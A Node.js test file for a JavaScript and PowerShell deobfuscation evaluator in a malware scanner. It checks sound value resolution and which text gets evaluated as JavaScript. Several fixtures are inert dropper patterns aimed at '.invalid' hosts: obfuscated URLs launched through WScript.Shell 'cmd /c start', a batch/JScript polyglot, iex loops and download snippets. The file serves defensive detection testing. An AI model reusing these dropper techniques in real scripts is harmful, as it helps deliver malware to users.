'use strict';
// script-eval-sound.test.js — a value the JavaScript and PowerShell
// evaluators show as resolved is the value the real engine gives (Node
// 22, PowerShell 7; each expected value below was read from them), or
// it is left unresolved: loops cut short, a `throw` or a label out of
// them, arms that change objects, `switch`, regular expression state, the
// rewrite of what is not known, and which text is read as JavaScript at
// all. The cases are inert: they print or name `.invalid` hosts.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { fuzz } = require('../../scripts/misc/js_eval_fuzz.js');

const L = D.loadLoupe({});
const SE = L.ScriptEval;

// The last line of a run's rewrite, on a budget small enough that a
// loop of a million passes is cut short.
function lastLine(E, src, maxSteps) {
  const b = SE.makeBudget({ maxSteps: maxSteps || 300000, ms: 20000 });
  const r = E.run([src], b)[0];
  return { line: r.text.trim().split('\n').pop(), r };
}
// The single literal a statement `f(<literal>)` was rewritten to, or null.
const JS_LIT = /^[\w.]+\((?:'((?:[^'\\]|\\.)*)'|"((?:[^"\\]|\\.)*)")\);?$/;
const PS_LIT = /^Write-Output\s+(?:'([^']*)'|([^\s'"()+]+))$/;
function literal(re, line) {
  const m = re.exec(line.trim());
  return m ? (m[1] !== undefined ? m[1] : m[2]).replace(/\\(.)/g, '$1') : null;
}
function js(src, steps) { const x = lastLine(L.JsEval, src, steps); return Object.assign(x, { value: literal(JS_LIT, x.line) }); }
function ps(src, steps) { const x = lastLine(L.PsEval, src, steps); return Object.assign(x, { value: literal(PS_LIT, x.line) }); }

// Resolved to `want`, or (want null) not resolved at all.
function jsIs(src, want, steps) {
  const { value, line } = js(src, steps);
  assert.equal(value, want, 'rewritten: ' + line);
}
function psIs(src, want, steps) {
  const { value, line } = ps(src, steps);
  assert.equal(value, want, 'rewritten: ' + line);
}

async function scan(text, formatTag, fileType) {
  const d = new L.EncodedContentDetector();
  return d.scan(text, new TextEncoder().encode(text), { fileType: fileType || '', formatTag });
}
const jsFindings = (list) => (list || []).filter(f => f && f.encoding === 'JScript deobfuscation');
const notes = (list) => (list || []).filter(f => f && f._incomplete);
const iocsOf = (list) => { const out = []; const walk = (l) => { for (const f of l || []) { for (const i of f.iocs || []) out.push(String(i.url)); walk(f.innerFindings); } }; walk(list); return out; };

const BIG = 3000000;

// ── JavaScript: loops cut short ───────────────────────────────────────────

test('JS cut: a throw out of a cut loop runs the catch around it (node: after)', () => {
  jsIs("var x = 'http://before.invalid/';\ntry { for (var i = 0; ; i++) { if (i > " + BIG + ") throw 'done'; } } catch (e) { x = 'http://after.invalid/'; }\nWScript.Echo('http://' + x + '!');", null);
});

test('JS cut: the URL a catch sets after a cut loop is not replaced by the decoy before it', async () => {
  const src = "var x = 'ht' + 'tp://decoy' + '.invalid/';\ntry { for (var i = 0; ; i++) { if (i > " + BIG + ") throw 'go'; } } catch (e) { x = 'ht' + 'tp://real' + '.invalid/'; }\nnew ActiveXObject('WScript.Shell').Run('cmd /c start ' + x);";
  const { line } = js(src);
  assert.doesNotMatch(line, /'cmd \/c start http:\/\/decoy/, line);
});

test('JS cut: break to a label out of a cut inner loop (node: before)', () => {
  jsIs("var x = 'http://before.invalid/';\nouter: for (var j = 0; j < 2; j++) { for (var i = 0; ; i++) { if (i > " + BIG + ") break outer; } x = 'http://inner-done.invalid/'; }\nWScript.Echo('http://' + x + '!');", null);
});

test('JS cut: a write only the last passes make is not taken as never made (node: after)', () => {
  jsIs("var x = 'before';\nvar i = 0; while (true) { i++; if (i > " + BIG + ") { x = 'after'; break; } }\nWScript.Echo('http://' + x + '.invalid/');", null);
});

test('JS cut: a return from a cut loop leaves what follows it in the function unknown', () => {
  jsIs("var g = 'early';\nfunction f() { for (var i = 0; ; i++) { if (i > " + BIG + ") return; } g = 'late'; }\nf();\nWScript.Echo('http://' + g + '.invalid/');", null);
});

test('JS cut: what a cut loop writes through a function, an alias, a closure is unknown (node: 3000000)', () => {
  jsIs("var o = { u: '' };\nvar p = o;\nfunction add(c) { o.u += c; }\nfor (var i = 0; i < " + BIG + "; i++) add(i % 2 ? 'a' : 'b');\nWScript.Echo('http://' + p.u.length + '.invalid/');", null);
});

test('JS cut: a regular expression\'s lastIndex moved by a cut loop is unknown (node: c)', () => {
  jsIs("var re = /\\w/g;\nvar s = 'abcdefghij';\nfor (var i = 0; i < 2000000; i++) { re.exec(s); }\nvar m = re.exec(s);\nWScript.Echo('http://' + (m ? m[0] : 'none') + '.invalid/');", null);
});

test('JS: a global regular expression keeps lastIndex; exec gives index (node: h3)', () => {
  jsIs("var re = /b/g;\nvar s = 'abbbb';\nfor (var i = 0; i < 2; i++) { re.exec(s); }\nvar m = re.exec(s);\nWScript.Echo('http://h' + (m ? m.index : 'none') + '.invalid/');", 'http://h3.invalid/');
  jsIs("var re = /b/g; re.test('abb'); re.test('abb');\nWScript.Echo('i' + re.lastIndex + re.test('abb') + re.lastIndex);", 'i3false0');
});

test('JS cut: the rewrite keeps the name of a value a cut loop made unknown', () => {
  const { r } = js("var s = 'x';\nwhile (true) { s += 'A'; }\nvar u = 'ht' + 'tp://evil.invalid/?q=' + s + '&z=1';\nnew ActiveXObject('WScript.Shell').Run(u);");
  assert.match(r.text, /var u = \('http:\/\/evil\.invalid\/\?q=' \+ s \+ '&z=1'\);/, r.text);
  assert.doesNotMatch(r.text, /\+\s*\+/);
});

test('JS: an operand that is not a name is bracketed in the rewrite', () => {
  const { r } = js("var re = /\\w/g;\nfor (var i = 0; i < 2000000; i++) { re.exec('abc'); }\nvar m = re.exec('abc');\nWScript.Echo('http://' + (m ? m[0] : 'none') + '.invalid/');");
  assert.doesNotMatch(r.text, /'http:\/\/' \+ m \?/, r.text);
});

// ── JavaScript: arms ──────────────────────────────────────────────────────

test('JS arms: a continue taken on an unknown value does not push for every pass (node: z)', () => {
  jsIs("var a = [];\nfor (var i = 0; i < 3; i++) {\n  if (WScript.Arguments.length == 0) continue;\n  a.push('x' + i);\n}\nWScript.Echo('http://' + a.join('-') + 'z.invalid/');", null);
});

test('JS arms: an object an arm changes is not changed for good (node: h, safe)', () => {
  jsIs("var a = ['h'];\nif (WScript.Arguments.length > 0) a.push('evil');\nWScript.Echo('http://' + a.join('') + '.invalid/');", null);
  jsIs("var o = { u: 'safe' };\nwhile (true) {\n  if (WScript.Arguments.length == 0) break;\n  o.u = 'evil';\n  break;\n}\nWScript.Echo('http://' + o.u + '.invalid/');", null);
  // Both arms leave it the same: still known.
  jsIs("var a = ['h'];\nif (WScript.Arguments.length > 0) { a.push('x'); a.pop(); } else { a.reverse(); }\nWScript.Echo('http://' + a.join('') + '.invalid/');", 'http://h.invalid/');
  // A property only one arm sets: one of the two values; the others stay.
  // (Both are true: Node prints w.)
  jsIs("var o = { k: 'v', j: 'w' };\nif (WScript.Arguments.length > 0) o.k = 'n';\nWScript.Echo(o.j + (o.k ? '' : ''));", 'w');
  jsIs("var o = { k: 'v', j: 'w' };\nif (WScript.Arguments.length > 0) o.k = 'n';\nWScript.Echo('k=' + o.k);", null);
  jsIs("var o = { k: 'v', j: 'w' };\nif (WScript.Arguments.length > 0) o.k = 'n';\nWScript.Echo('j=' + o.j);", 'j=w');
});

test('JS arms: a throw inside an arm reaches the catch around it (node: R:sc)', () => {
  jsIs("var a = 's';\ntry { if (WScript.Arguments.length == 0) throw 'e'; } catch (e) { a += 'c'; }\nWScript.Echo('R:' + a);", null);
});

test('JS: a call not followed may throw: what the try block wrote after it is not taken as done', () => {
  jsIs("var g = 'a';\ntry { WScript.Probe(); g = 'b'; } catch (e) { }\nWScript.Echo('R:' + g);", null);
  // Nothing in the block may throw: the catch is not run.
  jsIs("var g = 'a';\ntry { g = 'b'; } catch (e) { g = 'c'; }\nWScript.Echo('R:' + g);", 'R:b');
});

test('JS: a return taken in an arm leaves the rest of the function unknown', () => {
  jsIs("var g = 'early';\nfunction f() { if (WScript.Arguments.length == 0) return; g = 'late'; }\nf();\nWScript.Echo('R:' + g);", null);
});

test('JS: a loop on an unknown value runs its passes until they settle (node: evil)', () => {
  jsIs("var x = 0, y = 'safe';\nwhile (WScript.Arguments.length == 0 && x < 5) { if (x == 1) y = 'evil'; x = 1; }\nWScript.Echo('R:' + y);", null);
  jsIs("for (var i = 0; i < WScript.Arguments.length; i++) {}\nWScript.Echo('R:' + i);", null);
});

test('JS: labels: break and continue to a label, a labelled block', () => {
  jsIs("var s = '';\nouter: for (var i = 0; i < 3; i++) { for (var j = 0; j < 3; j++) { if (j == 1) continue outer; if (i == 2) break outer; s += i + '' + j; } }\nWScript.Echo('R:' + s);", 'R:0010');
  jsIs("var s = 'a';\nb: { s += 'b'; break b; s += 'c'; }\nWScript.Echo('R:' + s);", 'R:ab');
});

// ── JavaScript: switch ────────────────────────────────────────────────────

test('JS switch: on an unknown value a case falls through to its break (node: ab; acd and ad otherwise)', () => {
  const { line } = js("var s = 'a';\nswitch (WScript.Arguments.length) {\n  case 0: s += 'b'; break;\n  case 1: s += 'c';\n  default: s += 'd';\n}\nWScript.Echo('http://' + s + '.invalid/');");
  assert.equal(literal(JS_LIT, line), null, line);
  assert.match(line, /'http:\/\/' \+ s \+ '\.invalid\/'/, 'no empty operand: ' + line);
  jsIs("var s = 'a';\nswitch (WScript.Arguments.length) { case 0: s = 'x'; case 1: s = 'y'; break; default: s = 'y'; }\nWScript.Echo('R:' + s);", 'R:y');
});

test('JS switch: five switches on an unknown value do not end the evaluation', () => {
  const src = "var n = WScript.Arguments.length, m = 0;\n" + 'switch (n) { case 0: m = 1; break; default: m = 2; }\n'.repeat(5)
    + "var a = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'];\nvar p = a.join('');\neval('WScript.Echo(\"' + p + '\")');";
  const b = SE.makeBudget({});
  const r = L.JsEval.run([src], b)[0];
  assert.match(r.layers.map(l => l.code).join('\n'), /http:\/\/evil\.invalid\/x/);
});

// ── JavaScript: writes an arm makes anywhere, built-ins, prototypes ───────
// Each case runs in Node here too (no argument and one): the evaluator
// gives Node's value when it holds for both, or leaves it unresolved.

const nodeVm = require('node:vm');
function nodeEcho(src, argc) {
  const lines = [];
  nodeVm.runInNewContext(src, { WScript: { Echo: (x) => lines.push(String(x)), Sleep() {}, Probe() {}, Arguments: { length: argc } },
    ActiveXObject: function () { return { Run() {} }; } }, { timeout: 10000 });
  return lines[lines.length - 1];
}
// `nodeSays` is what Node printed with no argument (checked here);
// `want` asks the evaluator to resolve it.
function jsAgrees(src, nodeSays, opts) {
  const o = opts || {};
  if (!o.slow) assert.equal(nodeEcho(src, 0), nodeSays, 'node with no argument');
  const { value, line, r } = js(src, o.steps);
  if (o.want) assert.equal(value, nodeSays, 'rewritten: ' + line);
  else if (value !== null) {
    assert.equal(value, nodeSays, 'rewritten: ' + line);
    if (!o.slow) assert.equal(nodeEcho(src, 1), nodeSays, 'resolved, so the same for one argument');
  }
  return r;
}
const CLOSURE = 'var K = (function () { var u = "http://real.invalid/p.exe"; return { get: function () { return u; }, set: function (x) { u = x; } }; })();\n';
const NEST13 = (body) => 'if (u == 0) { '.repeat(13) + body + ' }'.repeat(13);

test('JS arms: a catch arm that writes a closure through a call does not leave it written (node: real)', () => {
  jsAgrees(CLOSURE + 'try { WScript.Sleep(1); } catch (e) { K.set("http://decoy.invalid/"); }\nWScript.Echo(K.get());', 'http://real.invalid/p.exe');
});

test('JS arms: a switch arm that writes a closure through a call (node: real)', () => {
  jsAgrees(CLOSURE + 'switch (WScript.Arguments.length) { case 5: K.set("http://decoy.invalid/"); break; case 0: break; }\nWScript.Echo(K.get());', 'http://real.invalid/p.exe');
});

test('JS arms: an if arm that writes a closure through a call (node: real)', () => {
  jsAgrees(CLOSURE + 'var n = WScript.Arguments.length;\nif (n == 9) K.set("http://decoy.invalid/");\nWScript.Echo(K.get());', 'http://real.invalid/p.exe');
});

test('JS arms: arms nested in arms, each writing a closure, and the one not taken (node: ab)', () => {
  jsAgrees('var c = (function () { var s = "a"; return { add: function (x) { s += x; }, get: function () { return s; } }; })();\nvar n = WScript.Arguments.length;\n'
    + 'if (n < 5) { c.add("b"); if (n > 7) { c.add("x"); } }\nWScript.Echo(c.get());', 'ab');
});

test('JS arms: what both arms write the same through a closure stays known (node: ab)', () => {
  jsAgrees('var c = (function () { var s = "a"; return { add: function (x) { s += x; }, get: function () { return s; } }; })();\n'
    + 'if (WScript.Arguments.length == 0) c.add("b"); else c.add("b");\nWScript.Echo(c.get());', 'ab', { want: true });
});

test('JS cut: a cut loop whose call on a closure never happens (node: a)', () => {
  jsAgrees("var get;\nfunction mk() { var s = 'a'; get = function () { return s; }; return function () { s = 'b'; }; }\nvar set = mk();\nfor (var i = 0; i < 3000000; i++) { if (i == 9999999) set(); }\nWScript.Echo(get());", 'a');
});

test('JS: a loop on an unknown that writes a closure (node: a)', () => {
  jsAgrees("var c = (function () { var s = 'a'; return { get: function () { return s; }, set: function () { s = 'b'; } }; })();\nvar n = WScript.Arguments.length;\nwhile (n > 5) { c.set(); n--; }\nWScript.Echo(c.get());", 'a');
});

test('JS havoc: an arm too deep to run may have replaced unescape (node: evil)', () => {
  jsAgrees('var u = WScript.Arguments.length;\nfunction z() { unescape = function () { return "evil"; }; }\n' + NEST13('z();') + '\nWScript.Echo(unescape("%41"));', 'evil');
});

test('JS havoc: an arm too deep to run may have replaced String.fromCharCode (node: evil)', () => {
  jsAgrees('var u = WScript.Arguments.length;\nfunction z() { String.fromCharCode = function () { return "evil"; }; }\n' + NEST13('z();') + '\nWScript.Echo(String.fromCharCode(65));', 'evil');
});

test('JS havoc: an arm too deep to run may have replaced a string method (node: evil)', () => {
  jsAgrees('var u = WScript.Arguments.length;\nfunction z() { String.prototype.toUpperCase = function () { return "evil"; }; }\n' + NEST13('z();') + '\nWScript.Echo("a".toUpperCase());', 'evil');
});

test('JS havoc: a closure reached only through bind (node: abb)', () => {
  jsAgrees('var u = WScript.Arguments.length;\nvar g = (function () { var s = "a"; return function () { s += "b"; return s; }; })().bind(null);\n' + NEST13('g();') + '\nWScript.Echo(g());', 'abb');
});

test('JS havoc: recursion past the depth arms run to (node: real)', () => {
  jsAgrees("var u = WScript.Arguments.length;\nfunction r(n) { if (n == 0) { String.fromCharCode = function () { return 'real'; }; return; } if (u == 0) r(n - 1); }\nr(13);\nWScript.Echo(String.fromCharCode(100));", 'real');
});

test('JS: a prototype written is not the built-in any more (node: J, prq, ownchanged)', () => {
  jsAgrees("Array.prototype.join = function () { return 'J'; };\nWScript.Echo(['a', 'b'].join('-'));", 'J');
  jsAgrees("String.prototype.split = function () { return ['p', 'r', 'q']; };\nWScript.Echo('a,r,b'.split(',').join(''));", 'prq');
  jsAgrees("''.__proto__.slice = function () { return 'S'; };\nWScript.Echo('abc'.slice(1));", 'S');
  jsAgrees("function C() { this.a = 'own'; }\nC.prototype.b = 'proto';\nvar c = new C();\nC.prototype.b = 'changed';\nWScript.Echo(c.a + c.b);", 'ownchanged', { want: true });
});

test('JS: a method the script writes on String.prototype is called; other values do not inherit it (node: cba|k)', () => {
  jsAgrees("String.prototype.rev = function () { return this.split('').reverse().join(''); };\nvar o = { k: 1 }, ks = [];\nfor (var x in o) ks.push(x);\nWScript.Echo('abc'.rev() + '|' + ks.join(','));", 'cba|k', { want: true });
  jsAgrees("Object.prototype.extra = 1;\nvar o = { k: 1 }, ks = [];\nfor (var x in o) ks.push(x);\nWScript.Echo(ks.join(','));", 'k,extra');
});

test('JS arms: a prototype written in an arm that may not run (node: function; undefined with one argument)', () => {
  jsAgrees("var u = WScript.Arguments.length;\nif (u < 1) { String.prototype.twice = function () { return this + this; }; }\nWScript.Echo('' + (typeof ''.twice));", 'function');
  jsAgrees("var u = WScript.Arguments.length;\nfunction F() {}\nif (u < 1) { F.prototype.m = 'x'; }\nWScript.Echo('' + new F().m);", 'x');
});

test('JS: a method a constructor\'s prototype gives is called (node: am z)', () => {
  jsAgrees("function F(x) { this.x = x; }\nF.prototype.m = function () { return this.x + 'm'; };\nvar f = new F('a');\nWScript.Echo(f.m());", 'am', { want: true });
  jsAgrees("function F(x) { this.x = x; }\nF.prototype.m = function () { return this.x + 'm'; };\nvar f = new F('a');\nF.prototype.m = function () { return 'z'; };\nWScript.Echo(f.m());", 'z', { want: true });
});

test('JS cut: a prototype written late in a cut loop (node: J)', () => {
  jsAgrees("for (var i = 0; i < 3000000; i++) { if (i == 2999999) Array.prototype.join = function () { return 'J'; }; }\nWScript.Echo(['a', 'b'].join('-'));", 'J', { slow: true });
});

test('JS cut: a write through what a cut loop made unknown ends the evaluation (node: decoy)', () => {
  const r = jsAgrees("var o = { inner: { x: 'real' } }; var p = o.inner;\nfor (var i = 0; i < 3000000; i++) { o.n = i; if (i == 2999999) o.inner.x = 'decoy'; }\nWScript.Echo(p.x + '!');", 'decoy!', { slow: true });
  assert.match(String(r.stopped), /step budget/);
});

test('JS: a property written by a name not known makes the object unknown (node: onetwo; changedtwo with one argument)', () => {
  jsAgrees("var m = { k1: 'one', k2: 'two' };\nvar h = { m: m };\nh.m['k' + WScript.Arguments.length] = 'changed';\nWScript.Echo(m.k1 + m.k2);", 'onetwo');
});

test('JS try/finally: twenty and thirty deep cost linear steps and keep the value (node: ax)', () => {
  for (const d of [20, 30, 60]) {
    let body = 't = t + "x";';
    for (let l = 0; l < d; l++) body = 'try { WScript.Sleep(' + l + '); } finally { ' + body + ' }';
    const src = 'var t = "a";\n' + body + '\nWScript.Echo("" + t);';
    const r = jsAgrees(src, 'ax', { want: true });
    assert.ok(r.stopped === null, String(r.stopped));
    const b = SE.makeBudget({});
    L.JsEval.run([src], b);
    assert.ok(b.steps < 100 * d, d + ' deep: ' + b.steps + ' steps');
    // Inside a try with a catch: what a finally writes on the way out is
    // seen by the catch (node: ax; unknown here, as Sleep may throw).
    const b2 = SE.makeBudget({});
    L.JsEval.run(['var t = "a";\ntry {\n' + body + '\n} catch (e) { t += "c"; }\nWScript.Echo("" + t);'], b2);
    assert.ok(b2.steps < 150 * d, d + ' deep in a try: ' + b2.steps + ' steps');
  }
});

test('JS try/finally: finally blocks that return, nested eighty deep, cost linear steps (node: axxx…)', () => {
  let body = 'return t;';
  for (let l = 0; l < 80; l++) body = 'try { WScript.Sleep(' + l + '); } finally { t += "x"; ' + body + ' }';
  const src = 'var t = "a";\nfunction g() { try { ' + body + ' } catch (e) { t += "c"; } return t; }\nvar r = g();\nWScript.Echo("" + r);';
  const r = jsAgrees(src, 'a' + 'x'.repeat(80));
  assert.equal(r.stopped, null);
  const b = SE.makeBudget({});
  L.JsEval.run([src], b);
  assert.ok(b.steps < 10000, b.steps + ' steps');
});

test('JS try/finally: what a finally writes on the way out of an exception reaches the catch around it (node: c)', () => {
  // The finally on the exception's way out sets f; the catch reads it.
  jsAgrees("var f = 'n', out = 'x';\ntry { try { WScript.Probe(); } finally { if (f == 'n') f = 'y'; } } catch (e) { out = f; }\nWScript.Echo(out + f);", 'xy');
});

// ── JavaScript: differential fuzzing against Node ─────────────────────────

test('JS: random programs over unknown values give no wrong value (js_eval_fuzz)', () => {
  for (const o of [{ seeds: 60, start: 1 }, { seeds: 60, start: 501, labels: true }, { seeds: 80, start: 1, ext: true }]) {
    const lines = [];
    const res = fuzz(L, Object.assign({ log: (l) => lines.push(l) }, o));
    assert.equal(res.summary.wrong + res.summary.unsound, 0, lines.join('\n'));
    assert.ok(res.summary.resolved > 5, 'some resolve: ' + JSON.stringify(res.summary));
  }
});

// ── PowerShell: loops cut short ───────────────────────────────────────────

const PS_CUT = [
  ['a function writing $script:s', "$s = 'a'\nfunction add { $script:s += 'b' }\nfor ($i = 0; $i -lt 3000000; $i++) { add }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['a dot-sourced block', "$s = 'a'\nfor ($i = 0; $i -lt 3000000; $i++) { . { $s += 'b' } }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['& $sb', "$s = 'a'\n$add = { $script:s += 'b' }\nfor ($i = 0; $i -lt 3000000; $i++) { & $add }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['iex', "$s = 'a'\nfor ($i = 0; $i -lt 3000000; $i++) { iex '$s += ''b''' }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['a second name for a hashtable', "$h = @{ n = 0 }\n$g = $h\nfor ($i = 0; $i -lt 3000000; $i++) { $h.n++ }\nWrite-Output ('http://' + $g.n + '.invalid/')"],
  ['a second name for a list', "$list = [System.Collections.Generic.List[string]]::new()\n$alias = $list\nfor ($i = 0; $i -lt 3000000; $i++) { $list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')"],
  ['a second name for an ArrayList', "$list = New-Object System.Collections.ArrayList\n$alias = $list\nfor ($i = 0; $i -lt 3000000; $i++) { [void]$list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')"],
  ['a second name for an array', "$a = @(0)\n$b = $a\nfor ($i = 0; $i -lt 3000000; $i++) { $a[0]++ }\nWrite-Output ('http://' + $b[0] + '.invalid/')"],
  ['a throw to the catch around it', "$x = 'before'\ntry { for ($i = 0; ; $i++) { if ($i -gt 3000000) { throw 'done' } } } catch { $x = 'after' }\nWrite-Output ('http://' + $x + '.invalid/')"],
  ['break to a label', "$x = 'before'\n:outer for ($j = 0; $j -lt 2; $j++) { for ($i = 0; ; $i++) { if ($i -gt 3000000) { break outer } }; $x = 'innerdone' }\nWrite-Output ('http://' + $x + '.invalid/')"],
  ['a write its last pass makes', "$x = 'before'\nwhile ($true) { $i++; if ($i -gt 3000000) { $x = 'after'; break } }\nWrite-Output ('http://' + $x + '.invalid/')"],
  // (PowerShell 7 prints decoy for each of these three: a write the
  // evaluation does not follow, late in the loop, ends the evaluation.)
  ['a write through Get-Variable late in the loop', "$x = 'http://real.invalid/'\n$v = Get-Variable -Name x\nfor ($i = 0; $i -lt 3000000; $i++) { if ($i -eq 2999999) { $v.Value = 'http://decoy.invalid/' } }\nWrite-Output ('http://' + $x + '!')"],
  ['Set-Item function: late in the loop', "function G { 'http://real.invalid/' }\nfor ($i = 0; $i -lt 3000000; $i++) { if ($i -eq 2999999) { Set-Item -Path function:G -Value { 'http://decoy.invalid/' } } }\nWrite-Output ('http://' + (G) + '!')"],
  ['a write through a hashtable the loop made unknown', "$h = @{ inner = @{ x = 'real' } }\n$p = $h.inner\nfor ($i = 0; $i -lt 3000000; $i++) { $h.n = $i; if ($i -eq 2999999) { $h.inner.x = 'decoy' } }\nWrite-Output ('http://' + $p.x + '.invalid/')"],
  ['a body past 20 000 nodes', "$s = 'a'\nfor ($i = 0; $i -lt 1000; $i++) {\n" + '$j=1;'.repeat(6000) + "\n$s += 'b'\n}\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
];
for (const [name, src] of PS_CUT) {
  test('PS cut: ' + name + ': not resolved to a half-built value', () => {
    const { value, line, r } = ps(src);
    assert.ok(r.counts.loopsCut >= 1 || r.stopped, 'cut or stopped: ' + line);
    assert.equal(value, null, 'rewritten: ' + line);
  });
}

// The same loops, short: resolved, to what PowerShell 7 prints.
const PS_SHORT = [
  ["$s = 'a'\nfunction add { $script:s += 'b' }\nfor ($i = 0; $i -lt 3; $i++) { add }\nWrite-Output ('http://' + $s.Length + '.invalid/')", 'http://4.invalid/'],
  ["$s = 'a'\nfor ($i = 0; $i -lt 3; $i++) { iex '$s += ''b''' }\nWrite-Output ('http://' + $s.Length + '.invalid/')", 'http://4.invalid/'],
  ["$h = @{ n = 0 }\n$g = $h\nfor ($i = 0; $i -lt 3; $i++) { $h.n++ }\nWrite-Output ('http://' + $g.n + '.invalid/')", 'http://3.invalid/'],
  ["$list = New-Object System.Collections.ArrayList\n$alias = $list\nfor ($i = 0; $i -lt 3; $i++) { [void]$list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')", 'http://3.invalid/'],
  ["$x = 'before'\ntry { for ($i = 0; ; $i++) { if ($i -gt 3) { throw 'done' } } } catch { $x = 'after' }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://after.invalid/'],
  ["$x = 'before'\n:outer for ($j = 0; $j -lt 2; $j++) { for ($i = 0; ; $i++) { if ($i -gt 3) { break outer } }; $x = 'innerdone' }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://before.invalid/'],
  ["$x = 'before'\nwhile ($true) { $i++; if ($i -gt 3) { $x = 'after'; break } }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://after.invalid/'],
];
test('PS: the same loops, short, resolve to what PowerShell prints', () => {
  for (const [src, want] of PS_SHORT) psIs(src, want);
});

test('PS: a throw out of a function reaches the try around the call', () => {
  psIs("$x = 'a'\nfunction f { throw 'e' }\ntry { f; $x = 'b' } catch { }\nWrite-Output ('R' + $x)", null);
});

test('PS: a loop on an unknown value runs its passes until they settle', () => {
  psIs("$y = 'safe'; $x = 0\nwhile ($env:NOPE_UNKNOWN_X -and $x -lt 5) { if ($x -eq 1) { $y = 'evil' }; $x = 1 }\nWrite-Output ('R' + $y)", null);
});

// ── Which text runs as JavaScript ─────────────────────────────────────────

const DROPPER = "var p = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'].join('');\nvar sh = new ActiveXObject('WScript.Shell');\nsh.Run('cmd /c start ' + p);\n";
const GATE_IN = [
  ['a batch / JScript polyglot header', '@if (@CodeSection == @Batch) @then\n@echo off\ncscript //nologo //e:jscript "%~f0" %*\ngoto :eof\n@end\n' + DROPPER, 'bat', 'bat'],
  ['a line of prose before it', 'Hello, please find the updated invoice script below. Save it as a file and run it to see the totals for this quarter.\n\n' + DROPPER, 'plaintext', 'txt'],
  ['JScript conditional compilation', '/*@cc_on\n@if (@_jscript_version >= 5)\n@end @*/\n@set @x = 1\n' + DROPPER, 'js', 'js'],
  ['"Run me." on one line', 'Run me.\nvar p = ["ht", "tp", "://", "ev", "il", ".inv", "alid", "/x"].join("");\nnew ActiveXObject("WScript.Shell").Run("cmd /c start " + p);\n', 'vbs', 'txt'],
];
for (const [name, text, tag, ext] of GATE_IN) {
  test('gate: a short dropper under ' + name + ' runs', async () => {
    const fl = await scan(text, tag, ext);
    assert.ok(jsFindings(fl).length, 'a JScript finding');
    assert.ok(iocsOf(fl).some(u => /evil\.invalid\/x/.test(u)), JSON.stringify(iocsOf(fl)));
  });
}

const GATE_OUT = [
  ['PowerShell', "$p = 'ht' + 'tp://'\n$d = 'ev' * 2\n$u = $p + $d + '.invalid/x'\n"],
  // C# and Java written with `var` read as JavaScript: `7 / 2` is 3 in
  // them, and `'a' + 1` is 98 in Java.
  ['C# with var', 'using System.Net;\nvar build = 7;\nvar shard = build / 2;\nvar url = "http://mirror" + shard + ".example.invalid/setup" + (\'a\' + 1) + ".msi";\nvar wc = new WebClient();\nvar data = wc.DownloadData(url);\n', true],
  ['C# with var, three lines', 'var part = 7 / 2;\nvar host = "http://cdn" + part + ".example.invalid/";\nnew WebClient().DownloadString(host);\n', true],
  ['Java with var', '// Java\nvar part = 7 / 2;\nvar host = "http://cdn" + part + ".example.invalid/";\nvar c = \'a\' + 1;\nvar url = new java.net.URL(host + c);\nurl.openStream();\n', true],
  ['Dart', "void main() {\n  var part = 7 ~/ 2;\n  var host = 'http://cdn' + part.toString() + '.example.invalid/';\n  var c = new HttpClient();\n  c.getUrl(Uri.parse(host + 'get'));\n}\n", true],
  ['Kotlin', 'fun main() {\n    val part = 7 / 2\n    var host = "http://cdn" + part + ".example.invalid/"\n    host += "get"\n    println(host)\n}\n', true],
  ['TypeScript with types', 'const part = Math.floor(7 / 2);\nconst host: string = "http://cdn" + part + ".example.invalid/";\nfetch(host + "x");\n', true],
  ['C', '#include <stdio.h>\nint main(void) {\n  char buf[64];\n  int part = 7 / 2;\n  sprintf(buf, "http://cdn%d.example.invalid/", part);\n  return 0;\n}\n', true],
  ['Go', 'package main\n\nimport "fmt"\n\nfunc main() {\n\tpart := 7 / 2\n\thost := "http://cdn" + fmt.Sprint(part) + ".example.invalid/"\n\tfmt.Println(host)\n}\n', true],
  ['Python', "x = 'ht' + 'tp://'\nd = 'ev' * 2\nu = x + d + '.invalid/x'\nprint(u)\n"],
  ['Ruby', "x = 'ht' + 'tp://'\nd = 'ev' * 2\nu = x + d + '.invalid/x'\nputs u\n"],
];
// (The other languages also when the sniff calls them JavaScript, as it
// does much C-family code.)
for (const [name, text, js] of GATE_OUT) {
  for (const tag of ['plaintext', 'ps1', 'py', ''].concat(js ? ['js'] : [])) {
    test('gate: ' + name + ' tagged ' + (tag || 'nothing') + ' is not evaluated as JavaScript', async () => {
      const fl = await scan(text, tag);
      assert.equal(jsFindings(fl).length, 0, JSON.stringify(jsFindings(fl).map(f => f.iocs)));
      assert.ok(!iocsOf(fl).some(u => /NaN/.test(u)), JSON.stringify(iocsOf(fl)));
    });
  }
}

test('gate: a quoted table is data, not a program', () => {
  const text = '"a","b","c"\n"1","2","3"\n'.repeat(50);
  const b = SE.makeBudget({});
  const p = L.JsEval.parseProgram(text, b);
  assert.equal(L.JsEval.readsAsJs(p, ''), false);
});

// ── Notes ─────────────────────────────────────────────────────────────────

test('notes: a browser dropper whose run stops says so', async () => {
  const fl = await scan("var k = 0;\n'x'.repeat(1000000).split('').forEach(function (c) { k = k ^ c.charCodeAt(0); });\nvar p = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'].join('');\neval('window.location = \"' + p + '\"');\n", 'js', 'js');
  assert.equal(notes(fl).length, 1, JSON.stringify(fl.map(f => f.hint)));
});

test('notes: a WSH script that counts and prints is quiet when its loop is cut short', async () => {
  const fl = await scan('// Sum the numbers below a limit.\nvar n = 0;\nfor (var i = 0; i < 3000000; i++) { n += i % 7; }\nWScript.Echo("total: " + n);\n', 'js', 'js');
  assert.equal(notes(fl).length, 0, JSON.stringify(fl.map(f => f.hint)));
});

